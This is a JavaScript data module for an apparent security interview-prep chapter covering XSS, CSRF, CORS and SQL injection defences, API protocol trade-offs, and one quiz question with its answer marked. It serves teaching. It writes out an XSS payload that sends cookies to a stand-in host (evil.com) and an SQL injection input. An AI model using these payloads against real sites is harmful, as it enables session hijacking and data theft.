// Chapter 30: Backend, Frontend & API Security Interview Track

export const SECURITY_DEFENSES = [
  {
    name: 'XSS (Cross-Site Scripting)',
    attack: 'Attacker injects `<script>fetch("evil.com?c="+document.cookie)</script>` into untrusted user input or innerHTML.',
    fix: 'Auto-escape output in React/templates, enforce strict `Content-Security-Policy (CSP)`, and store refresh tokens in `HttpOnly` cookies (unreadable by JS!).',
  },
  {
    name: 'CSRF (Cross-Site Request Forgery)',
    attack: 'A malicious tab silently submits a POST form to `bank.com/transfer` while the browser auto-attaches session cookies.',
    fix: 'Set `SameSite=Lax` or `Strict` cookies + verify an unpredictable anti-CSRF token header on state-changing requests.',
  },
  {
    name: 'CORS (Cross-Origin Resource Sharing)',
    attack: 'Browser security boundary that blocks random origins from reading responses from your API unless explicitly whitelisted.',
    fix: 'Return exact `Access-Control-Allow-Origin: https://yourapp.com` (never `*` alongside `Allow-Credentials: true`!) and handle `OPTIONS` preflights.',
  },
  {
    name: 'SQL Injection (SQLi)',
    attack: 'Concatenating `"SELECT * FROM users WHERE name = \'" + input + "\'"` lets `" \' OR 1=1 -- "` dump the entire table!',
    fix: 'ALWAYS use Parameterized Queries / Prepared Statements (`WHERE name = $1`) so user input is treated strictly as data, never executable SQL.',
  },
];

export const API_PROTOCOLS = [
  {
    id: 'rest',
    name: 'REST (HTTP / JSON)',
    transport: 'HTTP/1.1 or HTTP/2 · JSON',
    strength: 'Universal caching (CDN / ETag), stateless resources, rock-solid browser & external developer ergonomics.',
    tradeoff: 'Can suffer from over-fetching (returning 40 fields when UI needs 3) or N+1 waterfall round-trips.',
    bestFor: 'Public APIs, CRUD microservices, CDN-cacheable read endpoints.',
    packetLabel: 'GET /users/42 → 200 JSON {40 fields}',
  },
  {
    id: 'graphql',
    name: 'GraphQL',
    transport: 'Single POST /graphql · Typed Schema',
    strength: 'Client specifies the EXACT fields & nested relations in 1 round-trip — zero over-fetching for mobile/web dashboards!',
    tradeoff: 'Harder HTTP CDN caching; needs DataLoader batching to avoid N+1 database queries and depth limits against malicious queries.',
    bestFor: 'Complex frontend/mobile BFFs (Meta, GitHub, Shopify) combining multiple domain services.',
    packetLabel: 'POST { user(id:42) { name, topOrders } }',
  },
  {
    id: 'grpc',
    name: 'gRPC (Protobuf)',
    transport: 'HTTP/2 Multiplexing · Binary Protobuf',
    strength: '5–10× smaller & faster than JSON with strongly typed `.proto` contracts and bidirectional streaming.',
    tradeoff: 'Binary payload is not human-readable in DevTools; browser clients require a gRPC-Web proxy.',
    bestFor: 'Low-latency internal microservice-to-microservice RPC calls (Google, Uber, Netflix).',
    packetLabel: 'HTTP/2 Frame [0x0A 0x02 0x2A] · 0.4ms',
  },
  {
    id: 'ws',
    name: 'WebSockets (Full-Duplex)',
    transport: 'Persistent TCP Upgrade (ws:// / wss://)',
    strength: 'True bidirectional push with minimal frame overhead — server pushes live events instantaneously without polling.',
    tradeoff: 'Stateful connections require sticky load balancers + Redis Pub/Sub to fan out messages across gateway instances.',
    bestFor: 'Real-time chat, collaborative cursors (Figma/Docs), live trading tickers, multiplayer games.',
    packetLabel: '⇄ Persistent Full-Duplex Frame Stream',
  },
];

export const WEB_SECURITY_CHECK = {
  question: 'Why should Refresh Tokens be stored in an `HttpOnly; Secure; SameSite=Strict` cookie instead of `localStorage`?',
  options: [
    {
      id: 'a',
      text: 'Because JavaScript cannot read an `HttpOnly` cookie, protecting long-lived sessions from XSS script theft, while `SameSite=Strict` blocks CSRF attacks!',
      correct: true,
    },
    {
      id: 'b',
      text: 'Because `localStorage` deletes all data every 5 seconds.',
      correct: false,
    },
  ],
  explanation: 'Pair short-lived in-memory JWT Access Tokens (10–15 min) with `HttpOnly` rotating Refresh Cookies so neither XSS nor CSRF can hijack accounts easily.',
};
